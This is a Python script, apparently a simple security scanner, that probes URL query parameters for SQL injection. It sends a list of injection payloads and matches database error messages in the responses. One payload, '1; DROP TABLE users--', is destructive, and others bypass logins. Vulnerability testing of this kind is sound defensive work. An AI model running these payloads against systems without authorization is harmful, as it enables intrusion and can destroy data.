"""
Basic SQL Injection Detector
Tests URL parameters for common SQL injection vulnerabilities.
"""

import requests
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from typing import List, Dict

# Common SQL injection test payloads
SQLI_PAYLOADS = [
    "' OR '1'='1",
    "' OR '1'='1' --",
    "1' ORDER BY 1--",
    "1 UNION SELECT NULL--",
    "' AND 1=1--",
    "' AND 1=2--",
    "1; DROP TABLE users--",
    "admin'--",
]

# Error patterns that indicate SQL injection
ERROR_PATTERNS = [
    "sql syntax",
    "mysql_fetch",
    "sqlite3",
    "postgresql",
    "ora-01756",
    "unclosed quotation",
    "syntax error",
    "microsoft ole db",
    "odbc sql server",
    "warning: mysql",
    "you have an error in your sql",
    "pg_query",
    "unterminated string",
]


def detect_sqli(url: str) -> List[Dict]:
    """
    Test URL parameters for SQL injection vulnerabilities.

    Args:
        url: URL with query parameters to test

    Returns:
        List of findings
    """
    print(f"[+] SQL Injection Detection — {url}\n")

    parsed = urlparse(url)
    params = parse_qs(parsed.query)

    if not params:
        print("    \033[93m[!] No parameters found in URL\033[0m")
        return []

    findings = []

    for param_name, param_values in params.items():
        print(f"    Testing parameter: {param_name}")

        for payload in SQLI_PAYLOADS:
            test_params = dict(params)
            test_params[param_name] = [payload]

            test_query = urlencode(test_params, doseq=True)
            test_url = urlunparse(parsed._replace(query=test_query))

            try:
                response = requests.get(test_url, timeout=10)
                body = response.text.lower()

                for pattern in ERROR_PATTERNS:
                    if pattern in body:
                        finding = {
                            "parameter": param_name,
                            "payload": payload,
                            "pattern": pattern,
                            "status": response.status_code,
                        }
                        findings.append(finding)
                        print(
                            f"    \033[91m[!] Potential SQLi found!\033[0m"
                            f"\n        Parameter: {param_name}"
                            f"\n        Payload: {payload}"
                            f"\n        Pattern: {pattern}"
                        )
                        break

            except requests.RequestException:
                continue

    if not findings:
        print("    \033[92m[✓] No SQL injection detected\033[0m")

    return findings
